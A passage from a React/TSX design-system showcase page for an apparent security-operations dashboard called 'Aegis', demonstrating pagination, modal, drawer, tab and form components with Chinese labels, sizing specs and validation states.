            </div>

            <div className="p-5 rounded-2xl bg-white/70 dark:bg-slate-900/60 border border-slate-200/80 dark:border-white/10">
              <VariantHeader
                name="样式 D：紧凑运维分页（Compact）"
                subtitle="集成每页条数切换、首末页步进器与页码直达输入"
                selected={picks.pagination === 'compact（紧凑运维）'}
                onPick={() => setPicks((p) => ({ ...p, pagination: 'compact（紧凑运维）' }))}
              />
              <AegisPagination
                variant="compact"
                currentPage={compactPage}
                totalPages={24}
                totalItems={480}
                pageSize={compactPageSize}
                onPageChange={setCompactPage}
                onPageSizeChange={setCompactPageSize}
              />
            </div>

            <div className="grid grid-cols-1 lg:grid-cols-2 gap-4">
              <div className="p-5 rounded-2xl bg-white/70 dark:bg-slate-900/60 border border-slate-200/80 dark:border-white/10">
                <VariantHeader
                  name="样式 E：上下页区间导览（Stepper Card）"
                  subtitle="清晰展示当前条目区间，适合移动端或抽屉分页"
                  selected={picks.pagination === 'stepper-card（区间导览）'}
                  onPick={() => setPicks((p) => ({ ...p, pagination: 'stepper-card（区间导览）' }))}
                />
                <AegisPagination
                  variant="stepper-card"
                  currentPage={stepperPage}
                  totalPages={12}
                  totalItems={240}
                  pageSize={20}
                  onPageChange={setStepperPage}
                />
              </div>

              <div className="p-5 rounded-2xl bg-white/70 dark:bg-slate-900/60 border border-slate-200/80 dark:border-white/10">
                <VariantHeader
                  name="样式 F：流式进度加载更多（Load More）"
                  subtitle="适合实时日志流水或无限流列表底部追加加载"
                  selected={picks.pagination === 'load-more（流式加载）'}
                  onPick={() => setPicks((p) => ({ ...p, pagination: 'load-more（流式加载）' }))}
                />
                <AegisPagination
                  variant="load-more"
                  currentPage={1}
                  totalPages={1}
                  totalItems={240}
                  loadedCount={loadedCount}
                  loadingMore={loadingMore}
                  onPageChange={() => {}}
                  onLoadMore={() => {
                    setLoadingMore(true);
                    setTimeout(() => {
                      setLoadingMore(false);
                      setLoadedCount((c) => Math.min(240, c + 20));
                    }, 700);
                  }}
                />
              </div>
            </div>
          </div>
        </section>
      )}

      {/* 03. MODAL (3 width tiers + height limits + 2 styles) */}
      {showSection('modal') && (
        <section className="space-y-5">
          <SectionHeading
            index="03"
            title="弹框组件（Modal · 三档标准宽度与 2 种形态）"
            description="支持 560px / 760px / 960px 三档标准宽度、220px–85vh 高度限制、z-index: 1000 Portal 层级与 Drawer 互斥，提供磨砂居中与高危二次确认 2 种形态"
            pickedLabel={picks.modal}
          />

          {/* 三档标准宽度快捷预览台（依据最新弹框规范） */}
          <div className="p-6 rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10 flex flex-col items-center text-center gap-4">
            <p className="max-w-xl text-[13px] leading-relaxed text-slate-600 dark:text-slate-300">
              支持三档标准宽度（
              <span className="font-mono tabular-nums font-medium text-slate-800 dark:text-slate-100">
                {AEGIS_MODAL_SPEC.widths.standard}px
              </span>{' '}
              标准 /{' '}
              <span className="font-mono tabular-nums font-medium text-slate-800 dark:text-slate-100">
                {AEGIS_MODAL_SPEC.widths.wide}px
              </span>{' '}
              宽弹窗 /{' '}
              <span className="font-mono tabular-nums font-medium text-slate-800 dark:text-slate-100">
                {AEGIS_MODAL_SPEC.widths.ultra}px
              </span>{' '}
              超宽），高度限制{' '}
              <span className="font-mono tabular-nums font-medium text-slate-800 dark:text-slate-100">
                {AEGIS_MODAL_SPEC.heights.minPx}px–{AEGIS_MODAL_SPEC.heights.maxViewport}
              </span>
              ，层级{' '}
              <code className="font-mono text-xs text-violet-700 dark:text-violet-300">
                z-index: {AEGIS_MODAL_SPEC.zIndex}
              </code>
              ，打开前自动互斥关闭 Drawer。
            </p>
            <div className="flex flex-wrap items-center justify-center gap-3">
              <AegisButton variant="aurora" onClick={() => openModal('width-standard')}>
                标准 560px · 资产详情弹窗
              </AegisButton>
              <AegisButton
                variant="glass"
                leftIcon={<GitCompareArrows className="w-3.5 h-3.5" />}
                onClick={() => openModal('width-wide')}
              >
                宽 760px · 端口差异对比弹窗
              </AegisButton>
              <AegisButton variant="glass" onClick={() => openModal('width-ultra')}>
                超宽 960px · 批量规则表单
              </AegisButton>
            </div>
          </div>

          <div className="grid grid-cols-1 md:grid-cols-2 gap-4">
            {(
              [
                {
                  id: 'glass',
                  title: '磨砂居中弹框',
                  desc: '560px 标准宽 · 紫韵顶光简洁无图标头部 + 磨砂摘要条与表单组合',
                  btnVariant: 'aurora' as const,
                },
                {
                  id: 'danger',
                  title: '高危二次确认',
                  desc: '560px 标准宽 · 玫瑰警示摘要 + 节点名称输入防误操作',
                  btnVariant: 'danger' as const,
                },
              ] as const
            ).map((item) => (
              <div
                key={item.id}
                className="p-4 rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10 flex flex-col justify-between gap-4"
              >
                <div>
                  <h3 className="text-[15px] font-semibold text-slate-900 dark:text-white">
                    {item.title}
                  </h3>
                  <p className="mt-1 text-[11px] text-slate-500 dark:text-slate-400 leading-relaxed">
                    {item.desc}
                  </p>
                </div>
                <div className="flex items-center gap-2">
                  <AegisButton
                    variant={item.btnVariant}
                    onClick={() => openModal(item.id)}
                  >
                    预览
                  </AegisButton>
                  <AegisButton
                    variant="ghost"
                    onClick={() => setPicks((p) => ({ ...p, modal: item.title }))}
                  >
                    {picks.modal === item.title ? '已选' : '选用'}
                  </AegisButton>
                </div>
              </div>
            ))}
          </div>

          {/* 弹框宽度、高度、层级与互斥联动设计规范说明 */}
          <div className="rounded-xl border border-slate-200/80 dark:border-white/[0.07] bg-white/60 dark:bg-white/[0.025] px-4 py-3 grid grid-cols-1 sm:grid-cols-2 lg:grid-cols-4 gap-3 text-xs">
            <div>
              <p className="text-[11px] text-slate-400 dark:text-slate-500">三档标准宽度</p>
              <p className="mt-0.5 font-mono tabular-nums font-semibold text-slate-900 dark:text-slate-100">
                {AEGIS_MODAL_SPEC.widths.standard}px 标准 / {AEGIS_MODAL_SPEC.widths.wide}px 宽 /{' '}
                {AEGIS_MODAL_SPEC.widths.ultra}px 超宽
              </p>
            </div>
            <div>
              <p className="text-[11px] text-slate-400 dark:text-slate-500">高度限制规范</p>
              <p className="mt-0.5 font-mono tabular-nums font-semibold text-slate-900 dark:text-slate-100">
                min {AEGIS_MODAL_SPEC.heights.minPx}px · max {AEGIS_MODAL_SPEC.heights.maxViewport}（头尾固定内容滚动）
              </p>
            </div>
            <div>
              <p className="text-[11px] text-slate-400 dark:text-slate-500">层级与抽屉互斥</p>
              <p className="mt-0.5 font-mono tabular-nums font-semibold text-slate-800 dark:text-slate-200">
                z-index: {AEGIS_MODAL_SPEC.zIndex} · 自动关闭 Drawer
              </p>
            </div>
            <div>
              <p className="text-[11px] text-slate-400 dark:text-slate-500">圆角与内距规范</p>
              <p className="mt-0.5 font-mono font-medium text-slate-800 dark:text-slate-200">
                外框 16px · 头 px-6 py-4 · 体 p-6
              </p>
            </div>
          </div>
        </section>
      )}

      {/* 04. DRAWER (Floating rounded drawer only + Do/Don't & API spec) */}
      {showSection('drawer') && (
        <section className="space-y-5">
          <SectionHeading
            index="04"
            title="抽屉组件（Drawer · 悬浮圆角规范）"
            description="仅保留悬浮离边圆角抽屉，支持 540px / 460px 双档宽度、22px 空间骨架圆角、12px 视口留白与 z-index: 800（与 Modal 严格互斥）"
            pickedLabel={picks.drawer}
          />

          {/* 悬浮圆角抽屉快捷预览台 */}
          <div className="p-6 rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10 flex flex-col items-center text-center gap-4">
            <p className="max-w-xl text-[13px] leading-relaxed text-slate-600 dark:text-slate-300">
              悬浮离边设计（距离视口上/右/下边缘{' '}
              <span className="font-mono tabular-nums font-medium text-slate-800 dark:text-slate-100">
                {AEGIS_DRAWER_SPEC.viewportMarginPx}px
              </span>{' '}
              呼吸留白），四周{' '}
              <span className="font-mono tabular-nums font-medium text-slate-800 dark:text-slate-100">
                {AEGIS_DRAWER_SPEC.borderRadiusPx}px
              </span>{' '}
              空间骨架圆角、全周 1px 描边与柔顺阻尼滑入动效，头部无图标且遵循{' '}
              <code className="font-mono text-xs text-violet-700 dark:text-violet-300">
                px-6 py-4
              </code>
              ，层级{' '}
              <code className="font-mono text-xs text-violet-700 dark:text-violet-300">
                z-index: {AEGIS_DRAWER_SPEC.zIndex}
              </code>
              （与 Modal 严格互斥）。
            </p>
            <div className="flex flex-wrap items-center justify-center gap-3">
              <AegisButton
                variant="aurora"
                onClick={() => {
                  setPicks((p) => ({ ...p, drawer: 'floating（540px 悬浮圆角）' }));
                  openDrawer('md');
                }}
              >
                标准 {AEGIS_DRAWER_SPEC.sizes.md}px · 悬浮详情抽屉
              </AegisButton>
              <AegisButton
                variant="glass"
                onClick={() => {
                  setPicks((p) => ({ ...p, drawer: 'floating（460px 悬浮轻量）' }));
                  openDrawer('sm');
                }}
              >
                紧凑 {AEGIS_DRAWER_SPEC.sizes.sm}px · 悬浮轻量抽屉
              </AegisButton>
            </div>
          </div>

          {/* 设计规范与使用边界 */}
          <div className="space-y-3">
            <h3 className="text-[15px] font-semibold text-slate-900 dark:text-white font-display">
              设计规范与使用边界
            </h3>
            <div className="grid grid-cols-1 md:grid-cols-2 gap-4">
              <div className="p-5 rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10 space-y-4">
                <div className="flex items-center gap-2 text-emerald-600 dark:text-emerald-400 text-[13px] font-semibold">
                  <Check className="w-4 h-4 shrink-0" />
                  <span>推荐实践 (Do)</span>
                </div>
                <div className="space-y-3">
                  <div>
                    <p className="text-[13px] font-semibold text-slate-900 dark:text-slate-100">
                      保持四周 {AEGIS_DRAWER_SPEC.viewportMarginPx}px 视口留白与{' '}
                      {AEGIS_DRAWER_SPEC.borderRadiusPx}px 空间骨架圆角
                    </p>
                    <p className="mt-1 text-xs text-slate-500 dark:text-slate-400 leading-relaxed">
                      离边悬浮感大幅降低全高贴边面板的压迫感，严格遵循 Shell（22px）圆角与 4px 基准栅格，深浅双主题都更显轻盈现代。
                    </p>
                  </div>
                  <div>
                    <p className="text-[13px] font-semibold text-slate-900 dark:text-slate-100">
                      头部无图标，头尾保持 24px 横向内边距
                    </p>
                    <p className="mt-1 text-xs text-slate-500 dark:text-slate-400 leading-relaxed">
                      头部统一 px-6 py-4（15px 标题居上、11px 副标题居下）、主体 p-6、底部 px-6 py-3.5，头尾固定仅内容区滚动，与大圆角容器匹配更舒展的呼吸感。
                    </p>
                  </div>
                </div>
              </div>

              <div className="p-5 rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10 space-y-4">
                <div className="flex items-center gap-2 text-rose-600 dark:text-rose-400 text-[13px] font-semibold">
                  <X className="w-4 h-4 shrink-0" />
                  <span>避免误用 (Don&apos;t)</span>
                </div>
                <div className="space-y-3">
                  <div>
                    <p className="text-[13px] font-semibold text-slate-900 dark:text-slate-100">
                      禁止同时叠开 Modal 与 Drawer
                    </p>
                    <p className="mt-1 text-xs text-slate-500 dark:text-slate-400 leading-relaxed">
                      触发 Modal 时自动关闭 Drawer（双向互斥），保持单浮层视觉焦点与明确的操作层级。
                    </p>
                  </div>
                  <div>
                    <p className="text-[13px] font-semibold text-slate-900 dark:text-slate-100">
                      禁止混用全高贴边或非标圆角（如 18px）
                    </p>
                    <p className="mt-1 text-xs text-slate-500 dark:text-slate-400 leading-relaxed">
                      抽屉形态统一收口为悬浮圆角抽屉，禁止出现全高贴边、左侧深色导航或 10/14/18/24px 非标圆角与头部冗余图标。
                    </p>
                  </div>
                </div>
              </div>
            </div>
          </div>

          {/* 属性与样式接口 (API) */}
          <div className="space-y-3">
            <h3 className="text-[15px] font-semibold text-slate-900 dark:text-white font-display">
              属性与样式接口 (API)
            </h3>
            <div className="rounded-2xl border border-slate-200/80 dark:border-white/10 bg-white/75 dark:bg-slate-900/65 overflow-hidden">
              <div className="overflow-x-auto">
                <table className="w-full text-left border-collapse">
                  <thead>
                    <tr className="h-10 bg-slate-50/90 dark:bg-white/[0.03] border-b border-slate-200/80 dark:border-white/[0.08] text-xs font-semibold text-slate-500 dark:text-slate-400">
                      <th className="px-4 whitespace-nowrap">属性 / 令牌</th>
                      <th className="px-4 whitespace-nowrap">类型 / 规范值</th>
                      <th className="px-4 whitespace-nowrap">默认值</th>
                      <th className="px-4 whitespace-nowrap">规范说明</th>
                    </tr>
                  </thead>
                  <tbody className="divide-y divide-slate-200/70 dark:divide-white/[0.06] text-[13px]">
                    {[
                      {
                        prop: 'size',
                        type: "'sm' (460px) | 'md' (540px)",
                        def: "'md'",
                        note: '推荐 540px 标准悬浮详情抽屉宽度，轻量快捷面板可选 460px',
                      },
                      {
                        prop: 'borderRadius',
                        type: '22px (rounded-[22px])',
                        def: '22px',
                        note: '四周统一 Shell 空间骨架圆角 + 全周 1px 精致描边',
                      },
                      {
                        prop: 'viewportMargin',
                        type: '12px (p-3)',
                        def: '12px',
                        note: '悬浮离边外留白，距离视口上/右/下边缘统一 12px（4px 基准栅格）',
                      },
                      {
                        prop: 'headerPadding',
                        type: '头 px-6 py-4 · 体 p-6 · 尾 px-6 py-3.5',
                        def: '24px 横向',
                        note: '头部无图标（15px 标题 + 11px 副标题），头尾固定仅内容区滚动',
                      },
                      {
                        prop: 'zIndex',
                        type: '800',
                        def: '800',
                        note: '低于 Modal (1000)，且与 Modal 严格互斥（打开前自动关闭对方）',
                      },
                    ].map((row) => (
                      <tr key={row.prop} className="h-12">
                        <td className="px-4 font-mono font-semibold text-slate-900 dark:text-slate-100 whitespace-nowrap">
                          {row.prop}
                        </td>
                        <td className="px-4 font-mono text-xs text-violet-700 dark:text-violet-300 whitespace-nowrap">
                          {row.type}
                        </td>
                        <td className="px-4 font-mono text-xs text-slate-500 dark:text-slate-400 whitespace-nowrap">
                          {row.def}
                        </td>
                        <td className="px-4 text-xs text-slate-600 dark:text-slate-300">
                          {row.note}
                        </td>
                      </tr>
                    ))}
                  </tbody>
                </table>
              </div>
            </div>
          </div>
        </section>
      )}

      {/* 05. TABS (4 styles) */}
      {showSection('tabs') && (
        <section className="space-y-5">
          <SectionHeading
            index="05"
            title="Tab 选项卡组件（Tabs · 4 种形态）"
            description="流光胶囊、分段滑块、底部线性及独立描边标签，统一 14px 字体阶梯、tabular-nums 计数与 WAI-ARIA 键盘切换"
            pickedLabel={picks.tabs}
          />
          <div className="grid grid-cols-1 lg:grid-cols-2 gap-5">
            <div className="p-5 rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10">
              <VariantHeader
                name="样式 A：流光胶囊型（Capsule）"
                subtitle="与顶部主导航同源的水晶紫韵选中滑块"
                selected={picks.tabs === 'capsule（流光胶囊）'}
                onPick={() => setPicks((p) => ({ ...p, tabs: 'capsule（流光胶囊）' }))}
              />
              <AegisTabs
                variant="capsule"
                value={tabCapsule}
                onChange={setTabCapsule}
                items={[
                  { id: 'overview', label: '态势总览', icon: Activity },
                  { id: 'alerts', label: '实时告警', count: 12, icon: ShieldAlert },
                  { id: 'assets', label: '受影响资产', count: 4, icon: Server },
                ]}
              />
            </div>

            <div className="p-5 rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10">
              <VariantHeader
                name="样式 B：分段滑块型（Segmented）"
                subtitle="12px 外框 + 4px 内边距派生 8px 同心滑块，适合工具栏高频切换"
                selected={picks.tabs === 'segmented（分段滑块）'}
                onPick={() => setPicks((p) => ({ ...p, tabs: 'segmented（分段滑块）' }))}
              />
              <AegisTabs
                variant="segmented"
                value={tabSegmented}
                onChange={setTabSegmented}
                items={[
                  { id: 'all', label: '全部工单', count: 24 },
                  { id: 'pending', label: '待处理', count: 6 },
                  { id: 'progress', label: '处置中', count: 5 },
                  { id: 'done', label: '已闭环', count: 13 },
                ]}
              />
            </div>

            <div className="p-5 rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10">
              <VariantHeader
                name="样式 C：底部指示线型（Underline）"
                subtitle="轻盈排版，适合弹窗或抽屉内部二级页签"
                selected={picks.tabs === 'underline（底部指示线）'}
                onPick={() => setPicks((p) => ({ ...p, tabs: 'underline（底部指示线）' }))}
              />
              <AegisTabs
                variant="underline"
                value={tabUnderline}
                onChange={setTabUnderline}
                items={[
                  { id: 'timeline', label: '处置时间线', count: 5 },
                  { id: 'process', label: '进程树因果' },
                  { id: 'raw', label: '原始日志载荷' },
                  { id: 'playbook', label: 'SOAR 剧本' },
                ]}
              />
            </div>

            <div className="p-5 rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10">
              <VariantHeader
                name="样式 D：独立描边标签型（Pill Outline）"
                subtitle="支持多行自动折行，适合标签云或多维度快捷筛选"
                selected={picks.tabs === 'pill-outline（独立描边标签）'}
                onPick={() => setPicks((p) => ({ ...p, tabs: 'pill-outline（独立描边标签）' }))}
              />
              <AegisTabs
                variant="pill-outline"
                value={tabPill}
                onChange={setTabPill}
                items={[
                  { id: 'critical', label: '严重告警', count: 3 },
                  { id: 'high', label: '高危漏洞', count: 11 },
                  { id: 'exposure', label: '公网暴露', count: 5 },
                  { id: 'lateral', label: '横向移动', count: 2 },
                ]}
              />
            </div>
          </div>

          <div className="rounded-xl border border-slate-200/80 dark:border-white/[0.07] bg-white/60 dark:bg-white/[0.025] px-4 py-3 grid grid-cols-1 sm:grid-cols-2 lg:grid-cols-4 gap-3 text-xs">
            <div>
              <p className="text-[11px] text-slate-400 dark:text-slate-500">收敛形态</p>
              <p className="mt-0.5 font-mono font-semibold text-slate-900 dark:text-slate-100">
                4 种核心形态（胶囊/分段/线性/描边）
              </p>
            </div>
            <div>
              <p className="text-[11px] text-slate-400 dark:text-slate-500">圆角与轨道内距</p>
              <p className="mt-0.5 font-mono font-semibold text-slate-900 dark:text-slate-100">
                胶囊 rounded-full · 分段 12px→8px
              </p>
            </div>
            <div>
              <p className="text-[11px] text-slate-400 dark:text-slate-500">字号与计数对齐</p>
              <p className="mt-0.5 font-mono tabular-nums font-semibold text-slate-800 dark:text-slate-200">
                标签 14px (--fs-md) · 计数 12px tabular
              </p>
            </div>
            <div>
              <p className="text-[11px] text-slate-400 dark:text-slate-500">单行与键盘交互</p>
              <p className="mt-0.5 font-mono font-medium text-slate-800 dark:text-slate-200">
                whitespace-nowrap · ← / → / Home / End
              </p>
            </div>
          </div>
        </section>
      )}

      {/* 06. UNIFIED FORM SYSTEM (7 control groups) */}
      {showSection('form') && (
        <section className="space-y-5">
          <SectionHeading
            index="06"
            title="表单组件（Form · 7 类标准控件）"
            description="统一收口输入框、多文本输入框、下拉单选、下拉多选、选择框、单选及多选，严格对齐 31px 控件高度、12px 圆角、6px 标签间距与校验失败/通过/禁用态"
            pickedLabel={picks.form}
          />

          <div className="space-y-5">
            {/* 01 / 输入框 */}
            <div className="p-5 rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10 space-y-4">
              <VariantHeader
                name="01. 输入框（Input · 标准 / 校验失败 / 凭据显隐 / 禁用态）"
                subtitle="单行输入统一 31px 高度、12px Label、13px 输入值；error 态带玫瑰红描边、浅红底色与内联告警图标"
                selected={picks.form.includes('标准微弧')}
                onPick={() =>
                  setPicks((p) => ({ ...p, form: '标准微弧 + 可搜索/标签下拉 + 策略卡片组' }))
                }
              />
              <div className="grid grid-cols-1 md:grid-cols-2 gap-4">
                <AegisInput
                  required
                  label="目标主机名（正常态）"
                  value={inputStd}
                  onChange={(e) => setInputStd(e.target.value)}
                  placeholder="输入主机名或资产编号..."
                  helperText="支持精确匹配或通配符 * 检索"
                />
                {(() => {
                  const isValidIpv4 =
                    /^((25[0-5]|2[0-4]\d|1?\d?\d)\.){3}(25[0-5]|2[0-4]\d|1?\d?\d)$/.test(
                      inputIpError.trim()
                    );
                  return (
                    <AegisInput
                      required
                      label="白名单 IPv4 地址（校验失败态）"
                      status={isValidIpv4 ? 'success' : 'error'}
                      value={inputIpError}
                      onChange={(e) => setInputIpError(e.target.value)}
                      placeholder="例如 10.24.18.14"
                      helperText={
                        isValidIpv4
                          ? 'IPv4 地址格式校验通过'
                          : '格式校验失败：每段须为 0–255 的合法 IPv4 数值'
                      }
                    />
                  );
                })()}
                <AegisInput
                  type="password"
                  label="探针鉴权 Token（密文显隐）"
                  value={inputSecret}
                  onChange={(e) => setInputSecret(e.target.value)}
                  placeholder="输入 API 鉴权密钥..."
                  helperText="支持一键清空与右侧明文/密文切换"
                />
                <AegisInput
                  disabled
                  label="绑定专有网络（禁用态）"
                  value="vpc-core-shanghai-01"
                  onChange={() => {}}
                  clearable={false}
                  helperText="由资产平台自动同步，当前不可手动修改"
                />
              </div>
            </div>

            {/* 02 / 多文本输入框 */}
            <div className="p-5 rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10 space-y-4">
              <VariantHeader
                name="02. 多文本输入框（Textarea · 常规态 / 校验失败态）"
                subtitle="rounded-xl 外框、右下角 tabular-nums 字数统计（pb-7 预留安全距）与状态校验图标"
                selected={picks.form.includes('多文本')}
                onPick={() =>
                  setPicks((p) => ({ ...p, form: '标准微弧 + 多文本 + 下拉与策略卡片' }))
                }
              />
              <div className="grid grid-cols-1 md:grid-cols-2 gap-4">
                <AegisTextarea
                  label="策略变更说明（常规态）"
                  required
                  value={inputRemark}
                  onChange={(e) => setInputRemark(e.target.value)}
                  maxLength={200}
                  helperText="常规正文 13px，用于审批备注与审计说明"
                  placeholder="描述策略变更背景与影响范围..."
                />
                <AegisTextarea
                  label="高危操作审批理由（校验失败态）"
                  required
                  value={inputRemarkError}
                  onChange={(e) => setInputRemarkError(e.target.value)}
                  maxLength={200}
                  status={inputRemarkError.trim().length < 10 ? 'error' : 'success'}
                  helperText={
                    inputRemarkError.trim().length < 10
                      ? `校验失败：审批理由不得少于 10 个字符（当前 ${inputRemarkError.trim().length} 字）`
                      : '审批说明字数符合审计要求'
                  }
                  placeholder="请填写至少 10 个字符的审批原因..."
                />
              </div>
            </div>

            {/* 03 & 04 / 下拉框单选 + 下拉框多选 */}
            <div className="grid grid-cols-1 lg:grid-cols-2 gap-5">
              <div className="p-5 rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10 space-y-4">
                <VariantHeader
                  name="03. 下拉框单选（Select Single）"
                  subtitle="标准单选、可搜索单选（支持清空检索）、分组归类单选及必填校验失败态"
                  selected={picks.form.includes('可搜索')}
                  onPick={() =>
                    setPicks((p) => ({ ...p, form: '标准微弧 + 可搜索/标签下拉 + 策略卡片组' }))
                  }
                />
                <div className="space-y-4">
                  <AegisSelect
                    variant="standard"
                    required
                    clearable
                    label="策略生效集群（标准单选）"
                    options={SELECT_ASSET_OPTIONS}
                    value={selectStd}
                    onChange={setSelectStd}
                    helperText="统一 31px 高度，支持键盘上下键切换与一键清空"
                  />
                  <AegisSelect
                    variant="searchable"
                    label="目标资产域（可搜索过滤）"
                    options={SELECT_ASSET_OPTIONS}
                    value={selectSearch}
                    onChange={setSelectSearch}
                  />
                  <AegisSelect
                    variant="grouped"
                    label="按安全域分组选择节点（分组归类）"
                    options={SELECT_ASSET_OPTIONS}
                    value={selectGrouped}
                    onChange={setSelectGrouped}
                  />
                  <AegisSelect
                    variant="standard"
                    required
                    clearable
                    label="必填安全域选择（校验失败态）"
                    options={SELECT_ASSET_OPTIONS}
                    value={selectSingleError}
                    onChange={setSelectSingleError}
                    status={selectSingleError ? 'success' : 'error'}
                    helperText={
                      selectSingleError ? '已选定目标安全域' : '校验失败：请选择策略生效的目标安全域'
                    }
                    placeholder="请选择目标安全域..."
                  />
                </div>
              </div>

              <div className="p-5 rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10 space-y-4">
                <VariantHeader
                  name="04. 下拉框多选（Select Multi）"
                  subtitle="复选摘要多选 & 内联芯片多选 · 支持全选/清空、单标签移除与校验失败提示"
                  selected={picks.form.includes('标签下拉')}
                  onPick={() =>
                    setPicks((p) => ({ ...p, form: '标准微弧 + 可搜索/标签下拉 + 策略卡片组' }))
                  }
                />
                <div className="space-y-4">
                  <AegisSelect
                    variant="multi"
                    required
                    label="联动采集探针源（复选摘要多选）"
                    options={SENSOR_OPTIONS}
                    value={selectMulti}
                    onChange={setSelectMulti}
                    helperText={`当前已联动 ${selectMulti.length} 类传感器`}
                    placeholder="选择至少一个传感器..."
                  />
                  <AegisSelect
                    variant="tag-multi"
                    label="已启用检测引擎（内联标签多选）"
                    options={SENSOR_OPTIONS}
                    value={selectTagMulti}
                    onChange={setSelectTagMulti}
                    helperText="触发器内展示可移除标签芯片，超出 2 项自动折叠 +N"
                  />
                  <AegisSelect
                    variant="tag-multi"
                    required
                    label="必填关联防护传感器（校验失败态）"
                    options={SENSOR_OPTIONS}
                    value={selectMultiError}
                    onChange={setSelectMultiError}
                    status={selectMultiError.length === 0 ? 'error' : 'success'}
                    helperText={
                      selectMultiError.length === 0
                        ? '校验失败：请至少勾选 1 个采集传感器'
                        : `校验通过：已选择 ${selectMultiError.length} 项`
                    }
                    placeholder="请至少选择一个传感器..."
                  />
                </div>
              </div>
            </div>

            {/* 05 / 选择框（单项复选与开关滑块） + 06 / 单选 + 07 / 多选 */}
            <div className="grid grid-cols-1 lg:grid-cols-2 gap-5">
              {/* 05. 选择框 */}
              <div className="p-5 rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10 space-y-4">
                <VariantHeader
                  name="05. 选择框（Checkbox & Switch）"
                  subtitle="5px 微圆角复选框（含半选与必填报错态）及三档尺寸胶囊滑块开关"
                  selected={picks.form.includes('选择框')}
                  onPick={() =>
                    setPicks((p) => ({ ...p, form: '选择框 + 单多选卡片组合' }))
                  }
                />
                <div className="space-y-3">
                  <AegisCheckbox
                    checked={checkAutoIsolate && checkAuditLog}
                    indeterminate={checkAutoIsolate !== checkAuditLog}
                    onChange={(next) => {
                      setCheckAutoIsolate(next);
                      setCheckAuditLog(next);
                    }}
                    label="全选处置联动动作（支持 indeterminate 半选）"
                  />
                  <div className="pl-6 space-y-2.5">
                    <AegisCheckbox
                      checked={checkAutoIsolate}
                      onChange={setCheckAutoIsolate}
                      label="命中 P0 告警时自动下发微隔离"
                      description="阻断涉事容器东西向通信，保留 SSH 运维通道"
                    />
                    <AegisCheckbox
                      checked={checkAuditLog}
                      onChange={setCheckAuditLog}
                      label="同步归档 PCAP 原始流量包 14 天"
                    />
                  </div>
                  <div className="pt-2">
                    <AegisCheckbox
                      required
                      checked={checkConfirmError}
                      onChange={setCheckConfirmError}
                      status={checkConfirmError ? 'default' : 'error'}
                      label="确认已评估微隔离对核心业务连接的影响（校验失败态）"
                      helperText={
                        checkConfirmError ? undefined : '校验失败：提交隔离策略前必须勾选风险确认'
                      }
                    />
                  </div>
                </div>
                <div className="pt-3 border-t border-slate-200/70 dark:border-white/[0.07] space-y-3">
                  <AegisSwitch
                    checked={switchRealtime}
                    onChange={setSwitchRealtime}
                    label="实时行为引擎保护（标准滑块）"
                  />
                  <AegisSwitch
                    size="labeled"
                    checked={switchLabeled}
                    onChange={setSwitchLabeled}
                    label="自动响应剧本开关（ON / OFF 文本）"
                  />
                  <AegisSwitch
                    size="sm"
                    checked={switchCanary}
                    onChange={setSwitchCanary}
                    label="勒索诱饵监控（紧凑滑块）"
                  />
                </div>
              </div>

              {/* 06. 单选 + 07. 多选 */}
              <div className="p-5 rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10 space-y-5">
                <div className="space-y-3.5">
                  <VariantHeader
                    name="06. 单选（Radio · 水平单选 / 策略卡片 / 校验失败态）"
                    subtitle="纯圆弧选中点，支持行内平铺、12px 策略卡片与未选报错态"
                    selected={picks.form.includes('策略卡片')}
                    onPick={() =>
                      setPicks((p) => ({ ...p, form: '标准微弧 + 可搜索/标签下拉 + 策略卡片组' }))
                    }
                  />
                  <AegisRadioGroup
                    label="响应动作模式（水平单选）"
                    required
                    layout="horizontal"
                    value={radioMode}
                    onChange={setRadioMode}
                    options={[
                      { value: 'block', label: '阻断并告警' },
                      { value: 'alert', label: '仅告警' },
                      { value: 'monitor', label: '静默观测' },
                    ]}
                  />
                  <AegisRadioGroup
                    label="审批流级别（校验失败态）"
                    required
                    layout="horizontal"
                    value={radioErrorPick}
                    onChange={setRadioErrorPick}
                    status={radioErrorPick ? 'default' : 'error'}
                    helperText={
                      radioErrorPick ? undefined : '校验失败：请选择本次策略变更的审批人级别'
                    }
                    options={[
                      { value: 'sre', label: 'SRE 值班负责人' },
                      { value: 'sec', label: '安全总监审批' },
                    ]}
                  />
                  <AegisRadioGroup
                    label="防护严格等级（卡片单选）"
                    layout="card"
                    value={radioCardPlan}
                    onChange={setRadioCardPlan}
                    options={[
                      { value: 'strict', label: '严格拦截', description: '高危进程即刻冻结' },
                      { value: 'balanced', label: '均衡防护', description: '推荐生产环境使用' },
                      { value: 'audit', label: '仅审计观测', description: '只记录不阻断业务' },
                    ]}
                  />
                </div>

                <div className="pt-4 border-t border-slate-200/70 dark:border-white/[0.07] space-y-4">
                  <VariantHeader
                    name="07. 多选（Checkbox Group · 水平多选 / 策略卡片多选）"
                    subtitle="支持必填校验失败红框提示、horizontal 平铺排列与 card 网格多选卡片"
                    selected={picks.form.includes('策略卡片')}
                    onPick={() =>
                      setPicks((p) => ({ ...p, form: '标准微弧 + 可搜索/标签下拉 + 策略卡片组' }))
                    }
                  />
                  <AegisCheckboxGroup
                    label="高危暴露端口审计范围（校验失败态 · 勾选后恢复）"
                    required
                    layout="horizontal"
                    values={checkGroupList}
                    onChange={setCheckGroupList}
                    status={checkGroupList.length === 0 ? 'error' : 'success'}
                    helperText={
